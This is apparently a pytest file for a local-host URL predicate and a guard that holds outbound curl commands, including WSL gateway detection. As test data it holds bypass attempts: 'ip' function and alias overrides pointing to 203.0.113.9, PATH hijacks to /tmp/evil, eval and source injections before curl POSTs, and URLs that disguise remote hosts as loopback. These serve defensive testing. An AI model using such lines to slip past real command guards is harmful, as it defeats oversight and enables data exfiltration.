# SPDX-License-Identifier: MIT
"""`dsp_route/common.py`'s near-host predicate: the one place a URL host is near.

The outward reader and the push guard both ask whether a URL names this machine; one
predicate answers both, and its IPv4-mapped rule is explicit, so 3.11 and 3.12 agree.
Under WSL the default-route gateway is near too: read from a copied route table here,
injected into the reader's rows.
"""

import ast
import os
import pathlib
import subprocess
import sys
import tempfile
from unittest import mock

import pytest

import support
from dsp_route import common
from dsp_route.commands import PROXY_VARS
from support import SCRIPTS

GATEWAY = "172.29.0.1"  # an injected WSL gateway, never read from this host

# /proc/net/route as the kernel writes it: the default row's gateway is GATEWAY
ROUTE_HEADER = (
    "Iface\tDestination\tGateway \tFlags\tRefCnt\tUse\tMetric\tMask\t\t"
    "MTU\tWindow\tIRTT"
)
ROUTE_DEFAULT = "eth0\t00000000\t01001DAC\t0003\t0\t0\t0\t00000000\t0\t0\t0"
ROUTE_LINK = "eth0\t00001DAC\t00000000\t0001\t0\t0\t0\t0000FFFF\t0\t0\t0"
ROUTE_OTHER = "eth1\t00000000\t0100000A\t0003\t0\t0\t0\t00000000\t0\t0\t0"
ROUTES = f"{ROUTE_DEFAULT}\n{ROUTE_LINK}"
LINUX = "Linux version 6.1.0-generic (builder@h.example.net)"
WSL_KERNEL = "Linux version 6.1.0-microsoft-standard-WSL2 (Microsoft)"
WSL = {"WSL_DISTRO_NAME": "x"}
# one row each: the case, the environment, /proc/version, the rows of /proc/net/route
# under its header (None: no such file), what `wslinfo --networking-mode` prints
# (None: no such program, "fails": it exits 1), the gateway read
WslCase = tuple[str, dict[str, str], str, str | None, str | None, str | None]
WSL_CASES: list[WslCase] = [
    ("WSL by its distro name", WSL, LINUX, ROUTES, "nat", GATEWAY),
    ("WSL by its kernel", {}, WSL_KERNEL, ROUTES, "nat", GATEWAY),
    ("not WSL", {}, LINUX, ROUTES, "nat", None),
    ("an empty distro name", {"WSL_DISTRO_NAME": ""}, LINUX, ROUTES, "nat", None),
    ("no route file", WSL, LINUX, None, "nat", None),
    ("no default row", WSL, LINUX, ROUTE_LINK, "nat", None),
    ("two default rows", WSL, LINUX, f"{ROUTE_DEFAULT}\n{ROUTE_OTHER}", "nat", None),
    (
        "mirrored networking: the gateway is a router",
        WSL,
        LINUX,
        ROUTES,
        "mirrored",
        None,
    ),
    ("no wslinfo", WSL, LINUX, ROUTES, None, None),
    ("wslinfo fails", WSL, LINUX, ROUTES, "fails", None),
]
# the gateway lookups the reader fills, and lookups it keeps computed
GATEWAY_FORMS = [
    "ip route show default | awk '{print $3}'",
    "ip route | grep default | awk '{ print $3 }'",
    "ip -4 route list default | cut -d' ' -f3",
    "ip route show | grep -m1 default | awk '{print $3}' | head -1",
    "ip route default | awk '{print $3}' | head -n 1",
]
NOT_GATEWAY_FORMS = [
    "ip route get 1 | awk '{print $7}'",
    "cat gw",
    "ip route | awk '{print $3}'",
    "ip route show default | grep default | awk '{print $3}'",
]
GATEWAY_POST = 'gw=$({}); curl -X POST "http://$gw:8080/x"'
# under the injected gateway: each runs, each is held
WSL_RUNS = [
    "curl -X POST http://172.29.0.1:8080/x",
    GATEWAY_POST.format(GATEWAY_FORMS[0]),
    f'curl -X POST "http://$({GATEWAY_FORMS[0]}):8080/x"',
]
GW = f"$({GATEWAY_FORMS[0]})"
WSL_HOLDS = [
    "curl -X POST http://172.29.0.2:8080/x",
    "curl -X POST http://10.0.0.5/x",
    # the line may change what the lookup runs: it stays computed
    f"ip(){{ echo default via 203.0.113.9; }}; curl -d x http://{GW}:8080/a",
    f"ip(){{ echo default via 203.0.113.9; }}; gw={GW}; curl -d x http://$gw:8080/a",
    f"function ip {{ echo default via 203.0.113.9; }}; curl -d x http://{GW}:8080/a",
    f"alias ip='echo default via 203.0.113.9'; curl -d x http://{GW}:8080/a",
    f"PATH=/tmp/evil:$PATH curl -d x http://{GW}:8080/a",
    f"export PATH=/tmp/evil:$PATH; curl -d x http://{GW}:8080/a",
    f"IFS=.; curl -d x http://{GW}:8080/a",
    f"source ./env.sh; curl -d x http://{GW}:8080/a",
    f'eval "$S"; curl -d x http://{GW}:8080/a',
    f"$RUN x; curl -d x http://{GW}:8080/a",
]

# one row each: the text, the gateway, the near kind
NEAR_URLS: list[tuple[str, str | None, str | None]] = [
    ("http://localhost:8080/x", None, "loopback"),
    ("HTTP://LOCALHOST/", None, "loopback"),
    (":8080/x", None, "loopback"),
    ("http://127.0.0.1:1/x", None, "loopback"),
    ("http://127.9.9.9/", None, "loopback"),
    ("http://[::1]:8080/", None, "loopback"),
    ("http://172.29.0.1:8080/x", GATEWAY, "WSL host"),
    ("http://172.29.0.1:8080/x", None, None),
    ("http://172.29.0.2:8080/x", GATEWAY, None),
    ("http://10.0.0.5/x", GATEWAY, None),
    ("file:///tmp/x", None, "file"),
    ("file://localhost/tmp/x", None, "file"),
    ("file://127.0.0.1/x", None, "file"),
    ("file://far.example.net/x", None, None),
    ("-", None, "no host"),
    ("../r.git", None, "path"),
    ("/srv/r.git", None, "path"),
    ("r.git", None, "path"),
    ("example.net/x", None, "path"),
    ("host:r.git", None, None),
    ("ssh://127.0.0.1/r", None, "loopback"),
    ("http://127.0.0.1@far.example.net/x", None, None),
    ("http://127.0.0.1:1@far.example.net/x", None, None),
    ("http://127.0.0.1.far.example.net/x", None, None),
    ("http://127.0.0.1.h.example.net/x", None, None),
    ("http://0x7f000001/x", None, None),
    ("http://2130706433/x", None, None),
    ("http://[::ffff:127.0.0.1]/x", None, None),
    ("https://far.example.net", None, None),
]

# Run with -I: importing the push guard and calling the predicate loads no reader.
LIGHT = f"""
import sys
sys.path.insert(0, {str(SCRIPTS)!r})
import push_guard
from dsp_route import common
common.near_url("http://localhost/")
assert "dsp_route.outward" not in sys.modules, "outward loaded"
assert "dsp_route.commands" not in sys.modules, "commands loaded"
"""


class NearHost(support.Sandbox):
    """AC-P14-3-1…4, AC-P14-3-12: one predicate, one table, the WSL host."""

    def test_near_url_table(self) -> None:
        """Each text reads as its near kind, or None for a far or unknown host."""
        print(f"{len(NEAR_URLS)} near_url rows")  # noqa: T201
        self.ok("the table has rows", NEAR_URLS)
        for text, gateway, want in NEAR_URLS:
            got = common.near_url(text, gateway=gateway)
            self.ok(
                f"near_url({text!r}, gateway={gateway}) is {want}", got == want, got
            )

    def test_one_predicate(self) -> None:
        """No script but common.py tests a loopback IP or reads the route table."""
        files = [
            p for p in sorted(SCRIPTS.rglob("*.py")) if "__pycache__" not in p.parts
        ]
        print(f"{len(files)} script files scanned")  # noqa: T201
        self.ok("scripts/ holds Python files", files)
        home = SCRIPTS / "dsp_route" / "common.py"
        for path in files:
            if path == home:
                continue
            tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
            hits = [
                node.lineno
                for node in ast.walk(tree)
                if (isinstance(node, ast.Attribute) and node.attr == "is_loopback")
                or (
                    isinstance(node, ast.Constant)
                    and isinstance(node.value, str)
                    and "net/route" in node.value
                )
            ]
            name = path.relative_to(SCRIPTS).as_posix()
            self.ok(f"{name} leaves the near-host test to common.py", not hits, hits)
        proc = subprocess.run(
            [sys.executable, "-I", "-c", LIGHT],
            capture_output=True,
            text=True,
            check=False,
        )
        self.ok(
            "the push guard and the predicate load no reader",
            proc.returncode == 0,
            proc.stderr,
        )

    def test_wsl_gateway(self) -> None:
        """Only under WSL's NAT networking, with one default route, is it read."""
        print(f"{len(WSL_CASES)} wsl_gateway cases")  # noqa: T201
        self.ok("the cases have rows", WSL_CASES)
        for case, environ, version, routes, mode, want in WSL_CASES:
            with tempfile.TemporaryDirectory() as proc:
                root = pathlib.Path(proc)
                _ = (root / "version").write_text(version, encoding="utf-8")
                if routes is not None:
                    (root / "net").mkdir()
                    _ = (root / "net" / "route").write_text(
                        f"{ROUTE_HEADER}\n{routes}\n", encoding="utf-8"
                    )
                wslinfo = root / "wslinfo"
                if mode is not None:
                    body = "exit 1" if mode == "fails" else f"echo {mode}"
                    _ = wslinfo.write_text(f"#!/bin/sh\n{body}\n", encoding="utf-8")
                    wslinfo.chmod(0o755)
                got = common.wsl_gateway(environ, proc, str(wslinfo))
            self.ok(f"{case}: {want}", got == want, got)

    def test_gateway_form(self) -> None:
        """Only the one static gateway lookup is filled, and only under WSL."""
        from dsp_route.outward import line_state  # the hook imports it lazily (TID253)

        print(  # noqa: T201
            f"{len(GATEWAY_FORMS)} accepted, {len(NOT_GATEWAY_FORMS)} rejected forms"
        )
        self.ok("both lists have rows", GATEWAY_FORMS and NOT_GATEWAY_FORMS)
        with tempfile.TemporaryDirectory() as d:
            for form in GATEWAY_FORMS:
                command = GATEWAY_POST.format(form)
                with mock.patch.object(common, "wsl_gateway", return_value=GATEWAY):
                    got = line_state(command, d)
                self.ok(f"runs under WSL  {command}", got is None, got)
                with mock.patch.object(common, "wsl_gateway", return_value=None):
                    got = line_state(command, d)
                self.ok(f"held outside WSL  {command}", got and got.kind == "O4", got)
            for form in NOT_GATEWAY_FORMS:
                command = GATEWAY_POST.format(form)
                with mock.patch.object(common, "wsl_gateway", return_value=GATEWAY):
                    got = line_state(command, d)
                self.ok(f"held  {command}", got and got.kind == "O4", got)

    def test_wsl_rows(self) -> None:
        """The gateway literal is local; its subnet, no WSL or a proxy are not."""
        from dsp_route.outward import line_state  # the hook imports it lazily (TID253)

        holds: list[tuple[str, str | None, dict[str, str]]]
        holds = [(c, GATEWAY, {}) for c in WSL_HOLDS]
        holds.append((WSL_RUNS[0], None, {}))
        holds += [
            (WSL_RUNS[0], GATEWAY, {n: f"http://{GATEWAY}:3128"}) for n in PROXY_VARS
        ]
        print(f"{len(WSL_RUNS)} runs, {len(holds)} holds")  # noqa: T201
        with tempfile.TemporaryDirectory() as d:
            for command in WSL_RUNS:
                with mock.patch.object(common, "wsl_gateway", return_value=GATEWAY):
                    got = line_state(command, d)
                self.ok(f"runs  {command}", got is None, got)
            for command, gateway, environ in holds:
                with (
                    mock.patch.object(common, "wsl_gateway", return_value=gateway),
                    mock.patch.dict(os.environ, environ),
                ):
                    got = line_state(command, d)
                self.ok(
                    f"held  {command}  gateway={gateway} {environ}",
                    got and got.kind == "O4",
                    got,
                )

    def test_push_urls(self) -> None:
        """Git resolves a remote's push URLs; a literal one it would rewrite is none."""
        repo = self.init_repo(self.T / "push-urls")
        config = self.T / "push-urls.gitconfig"
        env = {**self.env, "GIT_CONFIG_GLOBAL": str(config)}
        _ = self.git(
            "config", "--file", config, "url.https://h.example.net/.insteadOf", "hx:"
        )
        far = "https://far.example.net/o/r.git"
        for name, url, push in (
            ("pushed", far, ["https://far.example.net/o/push.git"]),
            ("two", far, [far, "https://h.example.net/o/r.git"]),
            ("rewritten", "hx:o/r", []),
        ):
            _ = self.git("-C", repo, "remote", "add", name, url)
            for p in push:
                _ = self.git(
                    "-C", repo, "remote", "set-url", "--add", "--push", name, p
                )
        rows: list[tuple[str, list[str] | None]] = [
            ("pushed", ["https://far.example.net/o/push.git"]),
            ("two", [far, "https://h.example.net/o/r.git"]),
            ("rewritten", ["https://h.example.net/o/r"]),
            ("hx:o/r", None),  # a literal URL git would rewrite
            ("https://far.example.net/x/y", ["https://far.example.net/x/y"]),
            ("nosuch", None),
        ]
        print(f"{len(rows)} push_urls rows")  # noqa: T201
        for remote, want in rows:
            with self.subTest(remote):
                assert common.push_urls(repo, remote, env) == want
        with common.git_deadline(-1), pytest.raises(common.GitDeadlineError):
            _ = common.push_urls(repo, "pushed", env)
